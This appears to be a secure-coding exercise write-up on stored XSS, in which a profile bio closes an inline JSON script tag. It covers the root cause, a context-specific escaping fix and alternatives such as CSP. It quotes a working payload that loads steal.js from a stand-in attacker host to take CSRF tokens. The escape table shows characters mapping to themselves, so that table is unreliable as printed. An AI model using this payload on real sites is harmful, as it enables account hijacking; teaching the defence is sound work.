# 091 · A profile bio closed the page's inline script tag and loaded the attacker's JavaScript

## Problem
A community site renders public profile pages on the server and hands the
data to its front-end bundle in an inline script:

```html
<script>window.__PROFILE__ = {"user_id": 4211, "bio": "..."};</script>
<script src="/static/app.js"></script>
```

The JSON comes from `json.dumps(profile)`. The team had fixed XSS in the
HTML body years earlier (compare problem 014) and assumed JSON was safe,
because `json.dumps` escapes quotes and backslashes.

A user set their bio to:

```text
Hi!</script><script src=https://attacker.example.test/steal.js></script><script>
```

Every visitor to that profile loaded `steal.js` from the attacker's server,
which read the visitor's CSRF token and posted spam from their account. The
front-end also crashed on the page, because its data script was cut short.

## Root cause
Inside `<script>`, the **HTML parser runs first**. It treats the content as
raw text that ends at the first `</script` (case-insensitive), without
knowing anything about JavaScript strings. `json.dumps` never escapes `<`,
`>` or `/`, so the bio's `</script>` closes the element in the middle of
the string literal. The rest of the bio becomes new HTML: the tests show the
page splitting into 4 script elements instead of 2, one of them loading the
attacker's URL. Double quotes are escaped by JSON, which is why the payload
uses an unquoted `src` attribute.

The tempting fix, `html.escape(json.dumps(...))`, is wrong for this context:
browsers do not decode entities inside `<script>`, so `"` turns into
`&quot;` and the script is no longer valid JavaScript at all.

## Solution
`script_safe_json` in `solution.py` serialises with `json.dumps` and then
replaces five characters with JSON `\uXXXX` escapes:

| Character | Why |
|---|---|
| `<` → `<` | no `</script` or `<!--` can appear |
| `>` → `>` | no `-->` or stray tag end |
| `&` → `&` | safe even if the value ends up in an HTML attribute |
| U+2028, U+2029 | JavaScript before ES2019 treats them as line breaks inside strings (SyntaxError) |

The output is still valid JSON and a valid JavaScript literal, and it
decodes to exactly the original data (the tests round-trip the attacker's
bio, `I <3 tea & cake` and nested lists). This is the same approach as
Django's `json_script` filter and Rails' `json_escape`.
`naive_render_profile_page` keeps the original for comparison.

## Trade-offs
- An alternative is `<script type="application/json" id="profile">` plus
  `JSON.parse(el.textContent)` in the bundle. It still needs the same `<`
  escaping, but the data is never executed, which limits the damage of a
  mistake.
- A Content-Security-Policy without `'unsafe-inline'` (nonces or hashes)
  would have blocked the injected script and is worth adding as defence in
  depth; it does not fix the broken page.
- Escaping is specific to the context. This function is right for script
  content only; HTML body text, attributes and URLs each need their own
  encoder. Templating engines with context-aware auto-escaping avoid
  choosing by hand.

## Run
```bash
python -m unittest -v test_solution.py
```
